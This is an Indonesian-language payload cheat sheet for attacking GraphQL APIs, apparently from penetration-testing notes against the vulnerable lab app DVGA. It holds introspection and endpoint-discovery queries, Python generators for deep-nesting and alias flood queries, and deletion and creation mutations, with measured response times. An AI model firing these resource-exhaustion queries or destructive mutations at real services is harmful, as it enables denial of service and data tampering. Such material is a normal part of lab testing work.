# payload-graphql.md — template query dan jalur fallback

## 1. Introspection bertahap (paling murah dulu)

```graphql
{__typename}
```
```graphql
{__schema{types{name kind}}}
```
```graphql
{__type(name:"PasteObject"){fields{name args{name type{name kind ofType{name}}}}}}
```
```graphql
{__schema{queryType{fields{name}} mutationType{fields{name}}}}
```

Introspection penuh (klien `graphql`/`gql-cli` mengirim ini otomatis):
`query IntrospectionQuery{__schema{queryType{name} mutationType{name} types{...FullType}} fragment FullType on __Type{kind name fields(includeDeprecated:true){name}}}`

## 2. Peta relasi → siklus

Cari field objek yang menunjuk balik ke tipe induk (`owner`, `author`, `parent`, `pastes`, `posts`).
Setiap pasangan dua arah = satu level kedalaman.

## 3. Generator kedalaman (Python, kurung seimbang)

```python
def nest(d):
    q = "{pastes(public:true){id title owner{name"
    for _ in range(d - 1):
        q += " pastes{id title owner{name"
    return q + "}" * (2 * d + 1)
```
Cek `q.count("{") == q.count("}")` sebelum kirim.

## 4. Generator alias

```python
def alias(n, field="pastes(public:true){id title}"):
    return "{" + " ".join(f"a{i}:{field}" for i in range(n)) + "}"
```
Varian lebih mahal: alias × kedalaman (`a0:pastes{owner{pastes{...}}}` berulang) — biaya = N × kedalaman.

## 5. Fragment berulang

```graphql
query{a:pastes(public:true){...F} b:pastes(public:true){...F}} fragment F on PasteObject{id title owner{name}}
```
Fragment tidak menambah kedalaman, tetapi memperbanyak simpul yang dieksekusi per request.

## 6. Fallback bila introspection dimatikan

- Kirim field salah → banyak server membalas `Did you mean "x"?` (bocor nama field tetangga).
- Probe nama umum: `users`, `user(id:)`, `me`, `node(id:)`, `viewer`, `posts`, `paste(pId:)`.
- Baca bundle klien (`/main.js`, `/static/js/*.js`): cari `query `, `fragment `, `/graphql`.
- Coba `GET /graphql?query={__typename}`, `/graphiql`, `/playground`, `/altair`, `/voyager`, `/api-docs`.
- `__typename` selalu boleh walau introspection mati — pakai untuk memastikan endpoint masih hidup.

## 7. Mutasi bernilai (dampak integritas)

```graphql
mutation{createPaste(title:"hx",content:"x",public:true){paste{id}}}
mutation{deletePaste(id:11){status}}
```
Nama argumen berbeda per skema; ambil dari langkah 1 (`__type(name:"CreatePaste")`).

## 8. Matriks batas (DVGA, terukur)

| uji | hasil |
|---|---|
| kedalaman 8 / 10 / 12 | 200, 6,2 KB / 7,7 KB / 9,3 KB |
| kedalaman 20 / 30 | 200, 15,6 KB / 23,4 KB (tanpa batas) |
| alias 100 / 500 | 200, 0,82 s / 4,40 s |
| alias 1 000 / 2 000 | 200, 9,66 s / 15,99 s (0,84 MB) |
| timeout klien | `-m 20` rutin, `-m 120` untuk alias besar |

Bila target punya depth limit, gejalanya justru `errors: "maximum depth exceeded"` — itu temuan batas,
bukan kegagalan; catat angkanya.

## 9. Klien siap pakai

`graphql-cop -t http://host/graphql`, `graphw00f -d -t http://host`, `gql-cli http://host/graphql`,
`inql` (Burp). Semua hanya mengotomasi langkah 1-4; bukti tetap dari respons mentah.
